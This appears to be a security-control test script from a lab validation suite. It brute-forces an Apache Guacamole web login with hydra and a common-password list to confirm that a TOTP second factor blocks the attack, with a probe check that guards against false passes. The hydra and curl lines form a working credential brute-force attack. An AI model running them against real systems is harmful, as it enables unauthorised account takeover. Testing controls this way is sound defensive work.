#!/usr/bin/env bash
# S10 — Guacamole web login brute force (hydra). Control: Guacamole TOTP + lockout.
# corp->guac:8080 is an ALLOWED path (fw1), so the login endpoint is reachable;
# the second factor is what stops the brute force. Expect: no auth token (no 200).
SCEN=S10; . "$(dirname "$0")/../_lib.sh"
echo "[$SCEN] hydra against the Guacamole token endpoint..."
RES=$(at "
  printf 'guacadmin\nadmin\npassword\nchangeme\nletmein\n' > /tmp/gpw.txt
  # Inspect a single response code first.
  curl -s -o /dev/null -w 'probe:%{http_code}\n' -m6 -d 'username=guacadmin&password=x' http://$GUAC:8080/guacamole/api/tokens 2>/dev/null
  hydra -l guacadmin -P /tmp/gpw.txt -t2 -f -o /tmp/g.out \
    $GUAC -s 8080 http-post-form '/guacamole/api/tokens:username=^USER^&password=^PASS^:F=403' 2>&1 | tail -4
  cat /tmp/g.out 2>/dev/null")
echo "$RES" | sed 's/^/  /'
echo "$RES" | grep -qE 'login:.*password:' && worked "Guacamole password accepted (no 2FA)"
# LIVENESS ANCHOR. "No valid token" is only meaningful if the login endpoint was
# actually reachable. corp->guac:8080 is an ALLOWED path, so the probe above must
# return a real HTTP status; 000 / empty means Guacamole was down or unreachable
# and the brute force never happened — a false block (EI-001 lesson).
PROBE=$(echo "$RES" | grep -oE 'probe:[0-9]+' | head -1 | cut -d: -f2)
echo "  login endpoint probe status: ${PROBE:-none}"
if [ -z "${PROBE:-}" ] || [ "${PROBE:-0}" = "000" ]; then
  echo "[$SCEN] SETUP FAILED: the Guacamole token endpoint did not respond (probe="
  echo "  ${PROBE:-none}); the second factor cannot be credited with blocking a brute"
  echo "  force that never reached the server."
  exit 2
fi
blocked "no valid web token — TOTP second factor blocks the brute force"
